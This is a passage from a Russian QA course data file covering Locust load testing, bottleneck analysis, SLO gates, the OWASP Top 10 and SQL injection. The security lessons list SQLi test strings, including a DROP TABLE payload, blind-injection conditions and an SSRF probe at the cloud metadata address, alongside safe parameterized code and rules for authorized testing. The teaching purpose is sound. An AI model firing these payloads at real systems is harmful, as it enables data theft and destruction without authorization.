                  items: [
                    'SequentialTaskSet — задачи идут по порядку (как в жизни), а не случайно',
                    'random.randint для уникальных email — иначе БД задушится уникальным индексом',
                    'Разные q для поиска — разные запросы, разные индексы БД',
                    'promo: None / "SAVE10" / "WELCOME" — разные ветки бизнес-логики',
                    'Каждый виртуальный пользователь = отдельный токен, отдельная сессия',
                  ],
                },
                {
                  type: 'note',
                  text: 'Главная ошибка новичков — все 500 пользователей логинятся одним и тем же test@example.com. Это создаёт contention на одной строке БД, и нагрузка получается нереалистичной. Уникальные данные — обязательны.',
                },
                {
                  type: 'p',
                  text: 'Данные для нагрузки бывают двух видов: пул (CSV/фикстура) и генерация в рантайме. Пул даёт воспроизводимость и повторяемость прогона, генерация — разнообразие и отсутствие коллизий. На плато обычно нужен пул, размер которого заметно больше числа виртуальных пользователей.',
                },
                {
                  type: 'code',
                  caption: 'Пул пользователей из CSV',
                  lang: 'python',
                  code: 'import csv, itertools, random\n\nfrom locust import HttpUser, task\n\ndef load_users(path="users.csv"):\n    with open(path, newline="") as f:\n        return list(csv.DictReader(f))\n\nUSERS = load_users()\nprint("уникальных пользователей:", len(USERS))\n\nclass PoolUser(HttpUser):\n    def on_start(self):\n        # random — разнообразие; itertools.cycle — равномерное покрытие\n        self.user = random.choice(USERS)\n\n    @task\n    def profile(self):\n        self.client.get("/api/me", headers={"Authorization": self.user["token"]})',
                },
                {
                  type: 'note',
                  text: 'Если токены в пуле просрочены, тест покажет 401 и «сломается» не из-за нагрузки. Проверяйте срок действия и обновляйте пул перед прогоном; а если пул меньше числа воркеров — готовьтесь к гонкам на одних и тех же строках.',
                },
              ],
            },
            {
              id: 'qa-l39-s3',
              title: 'Проверь себя',
              type: 'quiz',
              quiz: {
                kind: 'single',
                question: 'Зачем в нагрузочном тесте нужен ramp-up (постепенный старт)?',
                options: [
                  { id: 'a', text: 'Чтобы сэкономить время теста' },
                  { id: 'b', text: 'Чтобы система прогрелась и не было эффекта spike' },
                  { id: 'c', text: 'Чтобы уменьшить нагрузку' },
                  { id: 'd', text: 'Так требует Locust' },
                ],
                correct: ['b'],
                explanation:
                  'При резком старте 500 пользователей — это spike: система не успевает прогреться (JIT, connection pool, кэши), получаете «ломается сразу». Ramp-up даёт системе прогреться и измеряет поведение на плато, а не переход.',
              },
            },
            {
              id: 'qa-l39-s4',
              title: 'Распределённая нагрузка',
              type: 'theory',
              blocks: [
                {
                  type: 'p',
                  text: 'Один ноутбук не «нагрузит» прод: упрётесь в CPU клиента (генерация запросов) и в сеть. Для больших нагрузок Locust поддерживает распределённый режим: мастер-воркер, нагрузка генерируется с N машин одновременно.',
                },
                {
                  type: 'code',
                  lang: 'bash',
                  caption: 'Master + workers',
                  code: '# На машине-мастере\nlocust -f locustfile.py --master --host=https://staging.example.com\n\n# На каждой машине-воркере\nlocust -f locustfile.py --worker --master-host=10.0.0.1\n\n# Или в Docker\ndocker run -d --name locust-worker locustio/locust \\\n  -f locustfile.py --worker --master-host=10.0.0.1',
                },
                {
                  type: 'list',
                  items: [
                    'Мастер управляет нагрузкой, не генерирует её',
                    'Воркеры генерируют нагрузку, каждый — свой пул виртуальных пользователей',
                    'RPS в отчёте — суммарный по всем воркерам',
                    'Альтернатива: Locust в Kubernetes (Helm chart) — автоскейл воркеров',
                    'Для 10k+ RPS нужны либо распределённые воркеры, либо k6 с его эффективной генерацией',
                  ],
                },
                {
                  type: 'note',
                  text: 'Правило: если один Locust-процесс упирается в 100% CPU, а система не нагружена — это клиент-боттлнек. Не «система справляется», а «мы не можем её нагрузить». Лечится распределённым режимом или более эффективным инструментом (k6 на Go).',
                },
                {
                  type: 'p',
                  text: 'Распределённый режим нужен, когда один процесс не может сгенерировать нагрузку: он упирается в CPU и сеть раньше, чем тестируемая система. Мастер только агрегирует результаты, воркеры генерируют трафик; часы на всех машинах должны быть синхронизированы, иначе метки времени разъедутся и отчёт будет противоречивым.',
                },
                {
                  type: 'table',
                  caption: 'Кто за что отвечает',
                  head: ['Роль', 'Что делает', 'Ресурсы'],
                  rows: [
                    ['Master', 'Собирает статистику, отдаёт UI, раздаёт задачи', '1–2 vCPU, память под агрегаты'],
                    ['Worker', 'Генерирует запросы, ведёт свои виртуальные сессии', 'CPU и сеть — основной лимит'],
                    ['Target', 'Тестируемая система, ничего не знает о нагрузке', 'Замеряем её метрики отдельно'],
                  ],
                },
                {
                  type: 'code',
                  caption: 'Мастер и воркеры',
                  lang: 'bash',
                  code: '# мастер\nlocust -f locustfile.py --master --host=https://staging.example.com\n\n# воркеры (на разных машинах)\nlocust -f locustfile.py --worker --master-host=10.0.0.1\n\n# или в Docker Compose: 1 мастер + 3 воркера\ndocker compose up --scale worker=3',
                },
                {
                  type: 'note',
                  text: 'Признак клиентского боттлнека: CPU процесса Locust 100%, а система не загружена. Это не «система справляется», а «мы не смогли её нагрузить». Лечится добавлением воркеров, но помните, что мастер тоже имеет предел по агрегации.',
                },
              ],
            },
            {
              id: 'qa-l39-s5',
              title: 'Проверь себя: параметры Locust',
              type: 'quiz',
              quiz: {
                kind: 'matching',
                question: 'Сопоставьте параметр Locust и его назначение',
                pairs: [
                  { left: '--users', right: 'Количество виртуальных пользователей' },
                  { left: '--spawn-rate', right: 'Скорость создания пользователей (ramp-up)' },
                  { left: '--run-time', right: 'Длительность теста' },
                  { left: '--headless', right: 'Без веб-интерфейса (для CI)' },
                ],
                explanation:
                  '--users — сколько всего. --spawn-rate — по сколько в секунду. --run-time — сколько длится. --headless — без UI для CI. Ещё: --csv для экспорта отчёта. В CI всегда --headless.',
              },
            },
          ],
        },
        {
          id: 'qa-l40',
          title: 'Анализ результатов и узкие места',
          minutes: 30,
          steps: [
            {
              id: 'qa-l40-s1',
              title: 'Как читать результаты нагрузочного теста',
              type: 'theory',
              blocks: [
                {
                  type: 'p',
                  text: 'Запустить тест — половина. Вторая половина — понять, что показали цифры, и найти узкое место. На собеседовании часто дают кейс: «RPS перестал расти, latency растёт. Что делать?».',
                },
                {
                  type: 'code',
                  lang: 'text',
                  caption: 'Типичный отчёт Locust (CSV)',
                  code: 'Type   Name              # reqs   # fails   Avg   p50   p95   p99   RPS\nGET    /                  12345     0 (0%)   45    40    80    150   45.2\nGET    /products          8901      12 (0.1%) 120   90    280   450   32.5\nPOST   /api/orders        1523      45 (3%)   850   600   2100  3500  5.6',
                },
                {
                  type: 'p',
                  text: 'Что видно: главная страница быстрая (p95 = 80 мс), товары медленнее (p95 = 280 мс), а создание заказа — катастрофа (p95 = 2.1 сек, 3% ошибок). Именно `/api/orders` — узкое место. Дальше ищем, что там: тяжёлый SQL, вызов внешнего API, блокировки.',
                },
                {
                  type: 'list',
                  items: [
                    'Высокий error rate (> 1%) — сразу смотреть логи и 5xx: таймауты, OOM, дедлоки',
                    'Растущая latency при стабильном RPS — упёрлись в bottleneck',
                    'Падающий RPS при стабильных пользователях — система в деградации (GC, утечки)',
                    'Ровный RPS с ростом p99 — «медленные хвосты»: тяжёлые запросы, полные сканы БД',
                    'p99 намного больше p95 — есть отдельный «жирный» запрос (например, экспорт)',
                  ],
                },
                {
                  type: 'h3',
                  text: 'Baseline и сравнение прогонов',
                },
                {
                  type: 'p',
                  text: 'Абсолютные цифры без точки отсчёта — это мнение. Сравнивать нужно с предыдущим прогоном на том же стенде, с теми же данными и профилем. Тогда «p95 вырос на 20%» становится фактом, а не ощущением, и по нему можно принимать решение о релизе.',
                },
                {
                  type: 'code',
                  caption: 'Сравнение двух прогонов с допуском',
                  lang: 'python',
                  code: 'def compare(baseline: dict, current: dict, tol: float = 0.15) -> None:\n    """Рост p95/p99/error_rate больше чем на tol — регрессия."""\n    for key in ("p95", "p99", "error_rate"):\n        b, c = baseline[key], current[key]\n        if b == 0:\n            print(f"{key}: базовая метрика 0, сравнение пропущено")\n            continue\n        delta = (c - b) / b\n        verdict = "REGRESSION" if delta > tol else "ok"\n        print(f"{key}: {b} -> {c} ({delta:+.0%}) {verdict}")\n\ncompare(\n    {"p95": 200, "p99": 450, "error_rate": 0.002},\n    {"p95": 260, "p99": 700, "error_rate": 0.004},\n)',
                },
                {
                  type: 'note',
                  text: 'Первый прогон после деплоя всегда медленнее: JIT, пустые кэши, холодный connection pool. Baseline снимайте после прогрева, иначе «регрессия» окажется эффектом первого запуска.',
                },
              ],
            },
            {
              id: 'qa-l40-s2',
              title: 'Где искать узкое место',
              type: 'theory',
              blocks: [
                {
                  type: 'p',
                  text: 'Нагрузка упирается в 4 базовых ресурса: CPU, память, диск, сеть. Плюс внешние зависимости (БД, кэш, сторонние API). Тестировщику не надо чинить — надо найти и передать разработчику с доказательствами.',
                },
                {
                  type: 'table',
                  caption: 'Симптом → где искать',
                  head: ['Симптом', 'Вероятная причина'],
                  rows: [
                    ['CPU 100% на app-сервере', 'Тяжёлые вычисления, неэффективный код, отсутствие кэша'],
                    ['CPU низкая, latency растёт', 'I/O wait: БД, диск, внешний API'],
                    ['CPU растёт после каждого теста', 'Утечка памяти, неэффективный GC'],
                    ['Много ошибок 5xx, в логах timeout', 'БД не справляется, connection pool исчерпан'],
                    ['RPS падает после часа теста', 'Утечка соединений, накопление логов, деградация кэша'],
                    ['p99 в 10 раз больше p95', 'Отдельный тяжёлый запрос (экспорт, отчёт)'],
                  ],
                },
                {
                  type: 'mermaid',
                  caption: 'Диагностика узких мест по метрикам',
                  code: `graph TD
                    Q{"CPU app<br/>сервера?"} -->|"100%"| CPU["Код: тяжёлые<br/>вычисления"]
                    Q -->|"< 50%"| IO{"Latency<br/>растёт?"}
                    IO -->|"Да"| IOWait["I/O wait:<br/>БД, диск, API"]
                    IO -->|"Нет"| OK["Всё в норме"]
                    CPU --> Fix1["Профилировать,<br/>кэшировать"]
                    IOWait --> Fix2["Оптимизировать<br/>SQL, добавить индекс"]`,
                },
                {
                  type: 'note',
                  text: 'Тестировщику важно уметь отличить «проблема в БД» от «проблема в коде» по симптомам. Если CPU app-сервера 100% — код. Если CPU низкая, но latency растёт — БД или сеть. Это простой и рабочий эвристический приём.',
                },
                {
                  type: 'h3',
                  text: 'Профилирование: снять доказательства',
                },
                {
                  type: 'p',
                  text: 'Профилирование отвечает на вопрос «где именно уходит время», пока нагрузочный тест отвечает «стало хуже». Задача тестировщика — не починить, а принести разработчику профиль, топ-запрос и график, чтобы обсуждение шло о фактах. Снимать метрики нужно на том же прогоне, где видна деградация.',
                },
                {
                  type: 'table',
                  caption: 'Уровень → инструмент → что показывает',
                  head: ['Уровень', 'Инструмент', 'Что показывает'],
                  rows: [
                    ['CPU приложения', 'py-spy, perf top', 'Горячие функции, а не догадки'],
                    ['SQL', 'pg_stat_statements, EXPLAIN ANALYZE', 'Топ запросов по времени и планы'],
                    ['Диск', 'iostat, iotop', 'IOPS, очередь, latency'],
                    ['Сеть', 'ss, tcpdump', 'Очередь соединений, ретрансмиты'],
                    ['Сервис целиком', 'APM (Grafana, OpenTelemetry)', 'Latency, RPS, ошибки по эндпоинтам'],
                  ],
                },
                {
                  type: 'code',
                  caption: 'Снять профиль и топ SQL',
                  lang: 'bash',
                  code: '# CPU-профиль Python-процесса на 30 секунд\npy-spy record -o profile.svg --pid 12345 --duration 30\n\n# топ-запросы PostgreSQL по суммарному времени\npsql -c "SELECT query, calls, total_exec_time, mean_exec_time\n           FROM pg_stat_statements\n           ORDER BY total_exec_time DESC LIMIT 10;"\n\n# самые медленные запросы из лога PostgreSQL\ngrep -oE \'duration: [0-9.]+ ms\' /var/log/postgresql/postgresql.log \\\n  | sort -k2 -rn | head',
                },
              ],
            },
            {
              id: 'qa-l40-s3',
              title: 'Проверь себя',
              type: 'quiz',
              quiz: {
                kind: 'single',
                question: 'RPS перестал расти, latency p95 растёт, CPU app-сервера 30%. Где искать проблему?',
                options: [
                  { id: 'a', text: 'В коде приложения — добавить больше CPU' },
                  { id: 'b', text: 'В БД или внешнем API — приложение ждёт, а не считает' },
                  { id: 'c', text: 'В сети — уменьшить латентность' },
                  { id: 'd', text: 'Это нормальное поведение — RPS всегда упирается' },
                ],
                correct: ['b'],
                explanation:
                  'CPU низкая, но latency растёт — классический признак I/O wait. Приложение ждёт БД, диск или внешний API. Если бы упирались в CPU — было бы 100%. Это первое, что проверяют при анализе bottleneck.',
              },
            },
            {
              id: 'qa-l40-s4',
              title: 'SLO-пороги: как не превратить тест в отчёт',
              type: 'theory',
              blocks: [
                {
                  type: 'p',
                  text: 'Нагрузочный тест без порогов — это «красивый отчёт, который никто не читает». Чтобы тест реально защищал прод, он должен валиться с exit code ≠ 0, если SLO нарушены. Так же, как обычные автотесты.',
                },
                {
                  type: 'code',
                  lang: 'python',
                  caption: 'check_slo.py — упасть, если SLO нарушен',
                  code: 'import csv, sys\n\ndef check(csv_path, max_p95, max_error_rate):\n    with open(csv_path) as f:\n        reader = csv.DictReader(f)\n        for row in reader:\n            if row["Name"].startswith("Aggregated"):\n                continue\n            p95 = int(row["95%"])\n            fails = int(row["# fails"])\n            reqs = int(row["# reqs"])\n            err = fails / max(reqs, 1)\n            if p95 > max_p95:\n                print(f"FAIL: {row[\'Name\']} p95={p95} > {max_p95}")\n                sys.exit(1)\n            if err > max_error_rate:\n                print(f"FAIL: {row[\'Name\']} error={err:.1%} > {max_error_rate:.1%}")\n                sys.exit(1)\n    print("PASS")\n\nif __name__ == "__main__":\n    check(sys.argv[1], max_p95=500, max_error_rate=0.01)',
                },
                {
                  type: 'list',
                  items: [
                    'SLO пороги задаются ДО теста: p95 ≤ 500 мс, error rate ≤ 1%',
                    'Скрипт парсит CSV (или JSON) и падает с exit code 1 при превышении',
                    'В CI такой шаг — обязательный; иначе тест не защищает прод',
                    'Пороги должны быть реалистичны: не «p95 < 10 мс», если система реально 200 мс',
                    'Один и тот же скрипт для всех эндпоинтов: разные пороги — в конфиге',
                  ],
                },
                {
                  type: 'note',
                  text: 'Идея — как SLO для нагрузочного теста: «если p95 > 500 мс или error > 1% — тест красный». Без этого «нагрузочный тест прошёл» ничего не значит. С этим — реальный индикатор, что система держит нагрузку в пределах SLO.',
                },
                {
                  type: 'p',
                  text: 'Порог должен жить в коде теста, а не в голове проверяющего. Тогда «нагрузочный тест прошёл» означает конкретное утверждение, а не «мы посмотрели на график и вроде норм». Падение с ненулевым exit code — единственный способ встроить это в CI. Отдельный порог на p99 ловит «жирные хвосты»: если p99 заметно выше p95, в системе есть отдельный тяжёлый сценарий, который стоит найти.',
                },
                {
                  type: 'code',
                  caption: 'Пороги k6: тест валится сам',
                  lang: 'javascript',
                  code: 'export const options = {\n  thresholds: {\n    http_req_duration: [\'p(95)<500\', \'p(99)<1500\'],\n    http_req_failed: [\'rate<0.01\'],\n    checks: [\'rate>0.99\'],\n  },\n};\n// k6 завершится с exit code 99, если порог нарушен,\n// и CI покрасит пайплайн без дополнительных скриптов',
                },
                {
                  type: 'note',
                  text: 'Пороги не должны быть «всегда зелёными»: если тест проходит на любой нагрузке, он ничего не проверяет. Раз в квартал пересматривайте их по актуальному SLO. Флаки в нагрузочном тесте — почти всегда признак нестабильного стенда или данных, а не случайности.',
                },
              ],
            },
            {
              id: 'qa-l40-s5',
              title: 'Проверь себя: инструменты диагностики',
              type: 'quiz',
              quiz: {
                kind: 'matching',
                question: 'Сопоставьте инструмент и что он показывает',
                pairs: [
                  { left: 'top / htop', right: 'CPU, память, процессы на сервере' },
                  { left: 'iostat', right: 'Диск: IOPS, latency, очередь' },
                  { left: 'pg_stat_statements', right: 'Топ тяжёлых SQL-запросов' },
                  { left: 'APM (Grafana/Prometheus)', right: 'Latency, RPS, error rate по сервисам' },
                ],
                explanation:
                  'top — CPU/RAM. iostat — диск. pg_stat_statements — SQL. APM — картина целиком. Тестировщику не надо чинить, но надо уметь снять метрики с каждого уровня и передать разработчику с доказательствами.',
              },
            },
          ],
        },
      ],
    },

    // ─────────────────────────────────────────────
    // m6 — Тестирование безопасности (было qa-m11)
    // ─────────────────────────────────────────────
    {
      id: 'qa-a-m6',
      title: 'Тестирование безопасности',
      lessons: [
        {
          id: 'qa-l41',
          title: 'OWASP Top 10',
          minutes: 30,
          steps: [
            {
              id: 'qa-l41-s1',
              title: 'Что такое OWASP и зачем Top 10',
              type: 'theory',
              blocks: [
                {
                  type: 'p',
                  text: 'OWASP (Open Worldwide Application Security Project) — некоммерческая организация, которая публикует открытые материалы по безопасности. Главный из них — OWASP Top 10: список десяти самых критичных рисков веб-приложений. Обновляется раз в 3–4 года, последняя версия — 2021.',
                },
                {
                  type: 'p',
                  text: 'OWASP Top 10 — это НЕ «полный список уязвимостей». Это «на что смотреть в первую очередь». На собеседовании попросят назвать 5–7 из списка и объяснить хотя бы одну. Поэтому — запомнить.',
                },
                {
                  type: 'note',
                  text: 'OWASP Top 10 — про веб-приложения. Для API есть OWASP API Security Top 10 (отдельный список, тоже 2023). Для мобильных — OWASP MASVS. Начинайте с веб — он самый частый.',
                },
                {
                  type: 'p',
                  text: 'Top 10 — это про веб-приложения. Для API есть отдельный список OWASP API Security Top 10 (2023), и он не совпадает с веб-списком: в API на первом месте не инъекции, а нарушения авторизации на уровне объектов. Для мобильных приложений — MASVS. Прежде чем строить чек-лист, определите, к какому классу относится проверяемая система.',
                },
                {
                  type: 'table',
                  caption: 'OWASP API Security Top 10 (2023)',
                  head: ['#', 'Категория', 'Суть'],
                  rows: [
                    ['API1', 'Broken Object Level Authorization', 'IDOR: доступ к чужому объекту по его идентификатору'],
                    ['API2', 'Broken Authentication', 'Слабая аутентификация, перебор, отсутствие MFA'],
                    ['API3', 'Broken Object Property Level Authorization', 'Mass assignment: клиент меняет поля, которые не должен'],
                    ['API4', 'Unrestricted Resource Consumption', 'Нет лимитов на размер, частоту и стоимость запросов'],
                    ['API5', 'Broken Function Level Authorization', 'Доступ к админ-функциям без соответствующей роли'],
                    ['API6', 'Unrestricted Access to Sensitive Business Flows', 'Бот выкупает товар или накручивает баллы'],
                    ['API7', 'Server Side Request Forgery', 'Сервер делает запрос во внутреннюю сеть по URL клиента'],
                    ['API8', 'Security Misconfiguration', 'CORS *, debug-эндпоинты, лишние методы'],
                    ['API9', 'Improper Inventory Management', 'Забытые версии API, старые эндпоинты без защиты'],
                    ['API10', 'Unsafe Consumption of APIs', 'Слепое доверие ответам сторонних сервисов'],
                  ],
                },
                {
                  type: 'note',
                  text: 'ASVS (Application Security Verification Standard) — не список рисков, а каталог проверяемых требований с уровнями 1–3. На собеседовании достаточно знать, что Top 10 отвечает «на что смотреть», а ASVS — «как проверять», и уметь назвать 3–4 категории из каждого списка.',
                },
              ],
            },
            {
              id: 'qa-l41-s2',
              title: 'Десять рисков 2021 года',
              type: 'theory',
              blocks: [
                {
                  type: 'table',
                  caption: 'OWASP Top 10 (2021)',
                  head: ['#', 'Категория', 'Суть'],
                  rows: [
                    ['A01', 'Broken Access Control', 'Пользователь получает доступ к тому, что ему нельзя (IDOR, обход авторизации)'],
                    ['A02', 'Cryptographic Failures', 'Слабые алгоритмы, пароли в открытом виде, HTTP вместо HTTPS'],
                    ['A03', 'Injection', 'SQL, NoSQL, OS, LDAP-инъекции — данные интерпретируются как код'],
                    ['A04', 'Insecure Design', 'Ошибки в архитектуре (не в коде): отсутствие rate limiting, слабая модель угроз'],
                    ['A05', 'Security Misconfiguration', 'Дефолтные пароли, открытые отладочные эндпоинты, лишние сервисы'],
                    ['A06', 'Vulnerable and Outdated Components', 'Устаревшие версии библиотек с известными CVE'],
                    ['A07', 'Identification and Authentication Failures', 'Слабые пароли, отсутствие MFA, слабая логика логина'],
                    ['A08', 'Software and Data Integrity Failures', 'Неподписанные обновления, доверие к данным из CI/CD'],
                    ['A09', 'Security Logging and Monitoring Failures', 'Атаки не логируются, нет оповещений'],
                    ['A10', 'Server-Side Request Forgery (SSRF)', 'Сервер по запросу пользователя делает HTTP-запрос во внутреннюю сеть'],
                  ],
                },
                {
                  type: 'p',
                  text: 'Что изменилось с 2017: Broken Access Control вырвался с 5-го на 1-е место. Добавились Insecure Design (A04), Integrity Failures (A08), SSRF (A10). XSS «растворился» внутри Injection. Ушёл «XML External Entities» (XXE) — его перевели в категорию «для продвинутых».',
                },
                {
                  type: 'note',
                  text: 'На собеседовании: «Что было на первом месте в OWASP Top 10 2021?» — Broken Access Control. Это не инъекции! Многие ошибаются, потому что привыкли думать про SQLi и XSS. Авторизация — самая частая и опасная дыра.',
                },
                {
                  type: 'h3',
                  text: 'Риск → механизм → проверка',
                },
                {
                  type: 'p',
                  text: 'Категория — это класс проблем, а не конкретный баг. Чтобы она стала тест-кейсом, нужны механизм (что именно ломается) и минимальная проверка (что сделать руками). Без второго шага чек-лист превращается в список терминов.',
                },
                {
                  type: 'table',
                  caption: 'Восемь категорий в формате тест-кейса',
                  head: ['Категория', 'Механизм', 'Минимальная проверка'],
                  rows: [
                    ['A01 Access Control', 'Подмена id или роли', 'Запрос с токеном другого пользователя'],
                    ['A02 Cryptographic Failures', 'HTTP, слабый хэш, секреты в логах', 'Проверить TLS/HSTS и формат хэшей паролей'],
                    ['A03 Injection', 'Конкатенация ввода в запрос', 'Нагрузки из урока про SQLi'],
                    ['A04 Insecure Design', 'Нет лимитов и антиавтоматизации', '100 запросов подряд на OTP и логин'],
                    ['A05 Misconfiguration', 'Debug, дефолтные пароли, лишние методы', 'GET /actuator, /debug, OPTIONS'],
                    ['A06 Vulnerable Components', 'Устаревшая библиотека с CVE', 'SCA-сканер в CI'],
                    ['A08 Integrity Failures', 'Неподписанные артефакты и данные', 'Проверить подпись и источник зависимостей'],
                    ['A10 SSRF', 'Сервер идёт по URL клиента', 'url=http://169.254.169.254/latest/meta-data/'],
                  ],
                },
                {
                  type: 'note',
                  text: 'Для каждой проверки формулируйте безопасное ожидаемое поведение заранее: «должен вернуться 403», «редирект запрещён», «токен не принимается». Иначе результат теста придётся трактовать на глаз, а это прямой путь к спору «это фича или баг».',
                },
              ],
            },
            {
              id: 'qa-l41-s3',
              title: 'Проверь себя',
              type: 'quiz',
              quiz: {
                kind: 'single',
                question: 'Какая категория стоит на первом месте в OWASP Top 10 2021?',
                options: [
                  { id: 'a', text: 'Injection (SQL, XSS)' },
                  { id: 'b', text: 'Broken Access Control' },
                  { id: 'c', text: 'Cryptographic Failures' },
                  { id: 'd', text: 'Security Misconfiguration' },
                ],
                correct: ['b'],
                explanation:
                  'Broken Access Control. Это изменение относительно 2017 года, когда инъекции были #1. Авторизация — самая частая дыра: пользователи получают доступ к чужим данным через смену ID, обход проверок и т. д.',
              },
            },
            {
              id: 'qa-l41-s4',
              title: 'Как использовать OWASP Top 10 в работе',
              type: 'theory',
              blocks: [
                {
                  type: 'p',
                  text: 'OWASP Top 10 — не «для галочки на собеседовании». Это практический чек-лист: с него начинают security-ревью новой фичи, его используют при найме пентеста, по нему строят безопасный SDLC.',
                },
                {
                  type: 'list',
                  items: [
                    'При проектировании: A04 Insecure Design — есть ли rate limiting, anti-automation, модель угроз',
                    'На код-ревью: A01 (права), A03 (инъекции), A02 (секреты/шифрование)',
                    'В CI: A06 (зависимости) — SCA-сканер (Dependabot, Trivy)',
                    'При релизе: A05 (конфигурация) — отключены ли debug-эндпоинты, дефолтные пароли',
                    'В проде: A09 (логирование) — логируются ли подозрительные действия',
                  ],
                },
                {
                  type: 'note',
                  text: 'Не пытайтесь «пройти все 10 пунктов» в одном PR — это невозможно. На каждый релиз выбирайте 2–3 категории, наиболее релевантные фиче, и проверяйте их глубоко. За год покроете всё.',
                },
                {
                  type: 'h3',
                  text: 'Границы легального тестирования',
                },
                {
                  type: 'p',
                  text: 'Тестирование безопасности — единственный вид тестирования, где неверное действие может быть правонарушением. Правила простые: только свои системы и только в согласованном объёме, письменное разрешение до первого запроса, минимальное влияние на данные, никакой выгрузки чужих данных. Если разрешения нет — вы не тестировщик, а атакующий.',
                },
                {
                  type: 'table',
                  caption: 'Что можно и что нельзя',
                  head: ['Допустимо в рамках согласованного теста', 'Недопустимо'],
                  rows: [
                    ['Читать свои данные и данные тестовых аккаунтов', 'Открывать и копировать данные реальных пользователей'],
                    ['Показать alert(1) в своём браузере', 'Красть cookie и токены реальных сессий'],
                    ['sqlmap на staging в согласованное окно', 'sqlmap --dump на проде'],
                    ['Проверить 403 на чужой объект', 'Массово перебирать id чужих объектов'],
                    ['Сообщить об уязвимости ответственно', 'Публиковать эксплойт до исправления'],
                  ],
                },
                {
                  type: 'note',
                  text: 'Стоп-сигналы: нет scope, нет окна, прод без письменного согласования, в задаче «проверь всё». В таких случаях останавливайтесь и уточняйте. Если в ходе проверки показались реальные PII — прекратите, не сохраняйте их в отчёте и сообщите ответственному.',
                },
              ],
            },
            {
              id: 'qa-l41-s5',
              title: 'Проверь себя: категории OWASP',
              type: 'quiz',
              quiz: {
                kind: 'matching',
                question: 'Сопоставьте категорию OWASP Top 10 и типичный пример',
                pairs: [
                  { left: 'A01 Broken Access Control', right: 'Пользователь открывает /admin и видит чужую панель' },
                  { left: 'A03 Injection', right: "Запрос ' OR '1'='1 возвращает всех пользователей" },
                  { left: 'A05 Security Misconfiguration', right: 'Открыт /debug с переменными окружения' },
                  { left: 'A06 Vulnerable Components', right: 'В библиотеке найдена CVE-2024-XXXX' },
                ],
                explanation:
                  'A01 — про доступ. A03 — про инъекции. A05 — про конфигурацию (открытые эндпоинты, дефолтные пароли). A06 — про устаревшие зависимости. На собеседовании QA middle спросят 2–3 категории с примерами — это база.',
              },
            },
          ],
        },
        {
          id: 'qa-l42',
          title: 'SQL-инъекции',
          minutes: 30,
          steps: [
            {
              id: 'qa-l42-s1',
              title: 'Как работает SQLi',
              type: 'theory',
              blocks: [
                {
                  type: 'p',
                  text: 'SQL-инъекция — это когда пользовательский ввод интерпретируется как SQL-код. Происходит, когда запрос «склеивается» из строк вместо использования параметров.',
                },
                {
                  type: 'code',
                  lang: 'python',
                  caption: 'Уязвимый код (псевдокод)',
                  code: '# Python с psycopg2 — плохо\nemail = request.form["email"]\nquery = f"SELECT * FROM users WHERE email = \'{email}\'"\ncursor.execute(query)\n\n# Пользователь вводит: \' OR \'1\'=\'1\' --\n# Итоговый запрос:\n# SELECT * FROM users WHERE email = \'\' OR \'1\'=\'1\' --\'\n# Возвращает ВСЕХ пользователей',
                },
                {
                  type: 'code',
                  lang: 'python',
                  caption: 'Безопасный код',
                  code: '# Параметризованный запрос — хорошо\nemail = request.form["email"]\ncursor.execute(\n    "SELECT * FROM users WHERE email = %s",\n    (email,),\n)\n# Ввод всегда экранируется, даже если содержит кавычки или "OR 1=1"',
                },
                {
                  type: 'list',
                  items: [
                    'Проверьте поля: логин, поиск, регистрация — все, где ввод идёт в БД',
                    'Простые полезные нагрузки для проверки: \' OR \'1\'=\'1\', \'; DROP TABLE users; --, " OR 1=1 --',
                    'Опасный признак: 500-я ошибка с текстом «SQL syntax error» — значит, запрос ушёл в БД',
                    'Если ошибок нет, но результат странный — тоже подозрительно',
                    'Лучший способ проверки — инструмент, а не вручную: SQLMap (см. урок 47)',
                  ],
                },
                {
                  type: 'note',
                  text: 'SQLi в 2025 всё ещё жив. По OWASP — часть категории A03 Injection. Причина — код, где запросы строятся через f-strings или конкатенацию. Лечится всегда параметризованными запросами или ORM — никакой магии.',
                },
                {
                  type: 'h3',
                  text: 'Механика: где именно рвётся запрос',
                },
                {
                  type: 'p',
                  text: 'SQL-парсер сначала разбирает строку на токены и только потом исполняет. Если ввод попал внутрь строкового литерала, кавычка в нём закрывает литерал, и всё дальнейшее парсер читает как синтаксис. Параметризация работает иначе: текст запроса и значения передаются отдельно (bind), поэтому кавычка остаётся данными, а не кодом.',
                },
                {
                  type: 'code',
                  caption: 'Три варианта одного запроса',
                  lang: 'python',
                  code: '# Парсер видит ввод внутри литерала: WHERE email = \'<ввод>\'\nemail = "a@x.com\' OR \'1\'=\'1\' --"\n\n# bind-параметры: ввод не попадает в текст запроса вообще\ncur.execute("SELECT * FROM users WHERE email = %s", (email,))\n\n# Опасная «защита»: ручное экранирование\nemail = email.replace("\'", "\'\'")   # ломается на диалектах и кодировках\n\n# Второй порядок: значение из БД снова попадает в текст запроса\ncur.execute("SELECT name FROM users WHERE id = 1")\nname = cur.fetchone()[0]\ncur.execute(f"SELECT * FROM audit WHERE name = \'{name}\'")  # SQLi',
                },
                {
                  type: 'note',
                  text: 'ORM не даёт гарантии: raw-запросы, order_by(user_input), extra() и конкатенация в фильтрах возвращают уязвимость. Проверяйте места, где пользовательский ввод влияет на имена колонок или сортировку, — параметризовать их нельзя, нужен allowlist.',
                },
              ],
            },
            {
              id: 'qa-l42-s2',
              title: 'Виды и нагрузка',
              type: 'theory',
              blocks: [
                {
                  type: 'table',
                  caption: 'Три вида SQLi',
                  head: ['Вид', 'Как работает', 'Пример'],
                  rows: [
                    ['In-band (классическая)', 'Результат сразу виден в ответе', '\' OR \'1\'=\'1\' -- возвращает все строки'],
                    ['Blind (слепая)', 'Ответа не видно, но можно задавать true/false вопросы', 'AND SUBSTRING(username,1,1) = \'a\''],
                    ['Out-of-band', 'Данные выгружаются через DNS/HTTP', 'EXTRACTVALUE через внешний сервер'],
                  ],
                },
                {
                  type: 'p',
                  text: 'На собеседовании: «Чем blind SQLi отличается от обычной?». Ответ: при blind результат не возвращается в UI, но можно задавать «да/нет» вопросы через TRUE/FALSE-условия и восстанавливать данные посимвольно. Медленно, но работает.',
                },
                {
                  type: 'note',
                  text: 'Blind SQLi — самый частый случай в реальных API. Возвращается общее «ошибка» без деталей, но запрос всё равно выполняется. Поэтому проверять надо не «выдаёт ли данные», а «ведёт ли себя по-разному при разных нагрузках».',
                },
                {
                  type: 'h3',
                  text: 'UNION, stacked queries и комментарии',
                },
                {
                  type: 'p',
